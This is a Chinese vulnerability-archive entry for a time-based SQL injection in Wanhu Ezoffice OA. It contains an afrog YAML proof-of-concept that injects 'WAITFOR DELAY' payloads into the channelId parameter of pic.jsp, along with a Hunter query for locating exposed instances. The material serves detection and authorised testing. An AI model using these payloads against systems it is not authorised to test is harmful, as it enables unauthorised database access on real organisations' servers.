---
title: 'wanhu-defaultroot-sqli-1: 万户 Ezoffice OA defaultroot SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户Ezoffice OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-defaultroot-sqli-1.yaml
biupoc_url: https://poc.biu.life/ti/Xj6o0ECuPyn1cjLj9p1VOh9-NzUR_3X_nkuoW9bA9Jf2RoUIq-iZ4X80Wg4cgfUd6v5-pt9rAmj1icYJ7zofjHJOGuz6VFQdpdnAY7iEm3y_yA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://cloud.tencent.com/developer/article/2443508
- https://cn-sec.com/archives/2480075.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getAutoCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-18749).md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2149995.html
---

# wanhu-defaultroot-sqli-1: 万户 Ezoffice OA defaultroot SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xj6o0ECuPyn1cjLj9p1VOh9-NzUR_3X_nkuoW9bA9Jf2RoUIq-iZ4X80Wg4cgfUd6v5-pt9rAmj1icYJ7zofjHJOGuz6VFQdpdnAY7iEm3y_yA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户Ezoffice OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hunter: app.name="万户 Ezoffice OA"

## PoC

```yaml
id: wanhu-defaultroot-sqli-1

info:
  name: 万户 Ezoffice OA defaultroot SQL注入
  author: zan8in
  severity: high
  verified: false
  description: |-
    Hunter: app.name="万户 Ezoffice OA"
  tags: wanhu,sqli
  created: 2023/12/08

rules:
  r0:
    request:
      method: GET
      path: /defaultroot/platform/portal/portlet/pic/pic.jsp?channelId=1
    expression: response.status == 200
    output: 
      t0: response.latency
  r1:
    request:
      method: GET
      path: /defaultroot/platform/portal/portlet/pic/pic.jsp?channelId=1 WAITFOR DELAY '0:0:5'--+
    expression: response.status == 200 && response.latency - t0 >= 4500
  r2:
    request:
      method: GET
      path: /defaultroot/platform/portal/portlet/pic/pic.jsp?channelId=1 WAITFOR DELAY '0:0:3'--+
    expression: response.status == 200 && response.latency - t0 >= 2500
  r3:
    request:
      method: GET
      path: /defaultroot/platform/portal/portlet/pic/pic.jsp?channelId=1 WAITFOR DELAY '0:0:5'--+
    expression: response.status == 200 && response.latency - t0 >= 4500
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_wanhu-defaultroot-sqli-1-万户-ezoffice-oa-defaultroot-sql注入.yaml`](../../pocs/2025/2025_wanhu-defaultroot-sqli-1-万户-ezoffice-oa-defaultroot-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-defaultroot-sqli-1.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17764549.html
- https://cloud.tencent.com/developer/article/2443508
- https://cn-sec.com/archives/2480075.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getAutoCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-18749).md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2149995.html
